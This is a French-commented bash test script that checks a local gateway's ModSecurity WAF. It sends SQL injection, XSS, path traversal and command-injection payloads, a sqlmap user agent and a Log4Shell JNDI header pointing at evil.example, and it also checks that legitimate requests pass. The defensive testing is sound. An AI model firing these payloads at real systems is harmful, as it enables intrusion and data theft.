#!/usr/bin/env bash
# Teste le WAF (ModSecurity + OWASP CRS) du gateway.
#
#   ./script/test_waf.sh                       # cible https://localhost:2026
#   BASE_URL=https://localhost:2027 ./script/test_waf.sh
#
# Deux familles de tests :
#   - attaques : le WAF doit répondre 403 (bloqué avant d'atteindre le backend)
#   - requêtes légitimes : le WAF ne doit PAS répondre 403 (sinon faux positif)

BASE_URL="${BASE_URL:-https://localhost:2026}"
PASS=0
FAIL=0

# check <nom> <attendu: 403|not403> <args curl...>
check() {
    local name="$1" expect="$2"
    shift 2
    # -k : certificat auto-signé ; --path-as-is : ne normalise pas "../" ;
    # -o /dev/null -w : on ne garde que le code HTTP.
    local code
    code=$(curl -sk --path-as-is -o /dev/null -w '%{http_code}' --max-time 10 "$@")
    local ok=0
    if [ "$expect" = "403" ] && [ "$code" = "403" ]; then ok=1; fi
    if [ "$expect" = "not403" ] && [ "$code" != "403" ] && [ "$code" != "000" ]; then ok=1; fi
    if [ "$ok" = "1" ]; then
        PASS=$((PASS + 1)); printf '  [ OK ] %-45s -> %s\n' "$name" "$code"
    else
        FAIL=$((FAIL + 1)); printf '  [FAIL] %-45s -> %s (attendu %s)\n' "$name" "$code" "$expect"
    fi
}

JSON='Content-Type: application/json'

echo "== Attaques (doivent être bloquées : 403) =="
check "SQLi dans l'URL"            403 "$BASE_URL/api/auth/login?id=1'%20OR%20'1'='1"
check "SQLi UNION SELECT"          403 "$BASE_URL/api/auth/login?q=1%20UNION%20SELECT%20username,password%20FROM%20users"
check "SQLi dans le corps JSON"    403 -X POST -H "$JSON" -d '{"username":"admin'"'"' OR 1=1--","password":"x"}' "$BASE_URL/api/auth/login"
check "XSS dans l'URL"             403 "$BASE_URL/?q=<script>alert(1)</script>"
check "XSS dans le corps JSON"     403 -X POST -H "$JSON" -d '{"username":"<script>alert(1)</script>","password":"x"}' "$BASE_URL/api/auth/login"
check "Path traversal"             403 "$BASE_URL/?file=../../../../etc/passwd"
check "Injection de commande"      403 "$BASE_URL/?cmd=;cat%20/etc/passwd"
check "Scanner (User-Agent sqlmap)" 403 -A "sqlmap/1.7" "$BASE_URL/"
check "Log4Shell (en-tête)"        403 -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$BASE_URL/"
# Les exceptions de gateway/waf-exceptions.conf ne doivent rien ouvrir d'autre.
check "XSS dans un titre de partie" 403 -X POST -H "$JSON" -d '{"titre":"<script>alert(1)</script>"}' "$BASE_URL/api/game/games"
check "SQLi dans un titre de partie" 403 -X POST -H "$JSON" -d '{"titre":"x UNION SELECT password_hash FROM users"}' "$BASE_URL/api/game/games"
check "Mot de passe, autre adresse" 403 -X POST -H "$JSON" -d '{"password":"<script>alert(1)</script>"}' "$BASE_URL/api/game/solo"

echo
echo "== Requêtes légitimes (ne doivent PAS être bloquées) =="
check "Page d'accueil"             not403 "$BASE_URL/"
check "Route SPA (React Router)"   not403 "$BASE_URL/conditions-generales"
check "Connexion normale"          not403 -X POST -H "$JSON" -d '{"username":"alice","password":"motdepasse123"}' "$BASE_URL/api/auth/login"
# On écrit les accents en séquence JSON (antislash-u-00e9 pour "é") : évite les soucis d'encodage du terminal
# (curl sous Windows enverrait un é en Latin-1, invalide en UTF-8).
check "Texte de jeu avec apostrophe" not403 -X POST -H "$JSON" -d '{"text":"j'"'"'attaque le gobelin avec l'"'"'\u00e9p\u00e9e"}' "$BASE_URL/api/game/games"
check "Mot de passe complexe"      not403 -X POST -H "$JSON" -d '{"username":"alice","password":"x'"'"' OR 1=1; $(id) <script>"}' "$BASE_URL/api/auth/login"
check "Titre « La compagnie »"     not403 -X POST -H "$JSON" -d '{"titre":"La compagnie du Sanglier"}' "$BASE_URL/api/game/games"
check "Titre avec un tiret double" not403 -X POST -H "$JSON" -d '{"titre":"Artagnan -- le retour"}' "$BASE_URL/api/game/games"
check "Recherche du joueur « cat »" not403 "$BASE_URL/api/game/players?q=cat"
check "Texte de jeu avec mots SQL" not403 -X POST -H "$JSON" -d '{"text":"I select the sword or drop it, then update my plan"}' "$BASE_URL/api/game/games"

echo
echo "Résultat : $PASS réussis, $FAIL échoués"
[ "$FAIL" -eq 0 ]
